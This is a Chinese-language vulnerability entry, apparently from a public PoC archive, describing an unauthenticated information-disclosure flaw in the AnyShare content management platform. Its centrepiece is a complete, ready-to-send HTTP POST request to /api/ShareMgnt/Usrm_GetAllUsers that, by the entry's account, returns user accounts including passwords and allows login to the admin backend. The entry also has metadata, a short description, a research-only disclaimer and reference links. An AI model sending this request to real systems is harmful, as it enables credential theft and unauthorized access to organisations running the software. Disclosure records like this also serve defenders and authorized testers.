---
title: 爱数AnyShare智能内容管理平台 /api/ShareMgnt/Usrm_GetAllUsers 信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄露
vendor: ''
product: 爱数AnyShare
published: '2024-11-29'
poc: Public
language: http
source: https://gobysec.net/updates#AnyShare
biupoc_url: https://poc.biu.life/ti/9RcNSQKLt0gTP_nFzdfv2nhVQO-8RfVawg-lP8hpUGIHsbfJMK5DiqKJ5IUs6dE1yeWL63N3SWyYY29alkWVRh_4Y3RlUHXYRwRd3JCtAJX58pt7mPMTRNaSjyd6den3esZz78yxr0rsdjBFkh4Bs7gJ_F8
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%8A%E6%B5%B7%E7%88%B1%E6%95%B0%E4%BF%A1%E6%81%AF/%E7%88%B1%E6%95%B0AnyShare%E6%99%BA%E8%83%BD%E5%86%85%E5%AE%B9%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0Usrm_GetAllUsers%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3835976.html
- https://github.com/Bu0uCat/AnyShare-
- https://pentest-tools.com/vulnerabilities-exploits/aishu-anyshare-information-disclosure_25833
- https://s4e.io/tools/aishu-anyshare-information-disclosure
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
---

# 爱数AnyShare智能内容管理平台 /api/ShareMgnt/Usrm_GetAllUsers 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9RcNSQKLt0gTP_nFzdfv2nhVQO-8RfVawg-lP8hpUGIHsbfJMK5DiqKJ5IUs6dE1yeWL63N3SWyYY29alkWVRh_4Y3RlUHXYRwRd3JCtAJX58pt7mPMTRNaSjyd6den3esZz78yxr0rsdjBFkh4Bs7gJ_F8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄露
- **影响产品**：爱数AnyShare
- **收录日期**：2024-11-29
- **PoC 状态**：Public

## 描述

爱数 AnyShare智能内容管理平台 Usrm_GetAllUsers 接口存在信息泄露漏洞，未经身份认证的攻击者可获取用户名密码等敏感信息。可登录后台，使系统处于极不安全状态。

## PoC

```http
POST /api/ShareMgnt/Usrm_GetAllUsers HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 7
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36

[1,100]
```

独立文件：[`pocs/2024/2024_爱数anyshare智能内容管理平台-api-sharemgnt-usrm-getallusers-信息泄露漏洞.http`](../../pocs/2024/2024_爱数anyshare智能内容管理平台-api-sharemgnt-usrm-getallusers-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#AnyShare
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%8A%E6%B5%B7%E7%88%B1%E6%95%B0%E4%BF%A1%E6%81%AF/%E7%88%B1%E6%95%B0AnyShare%E6%99%BA%E8%83%BD%E5%86%85%E5%AE%B9%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0Usrm_GetAllUsers%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3835976.html
- https://github.com/Bu0uCat/AnyShare-
- https://pentest-tools.com/vulnerabilities-exploits/aishu-anyshare-information-disclosure_25833
- https://s4e.io/tools/aishu-anyshare-information-disclosure
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
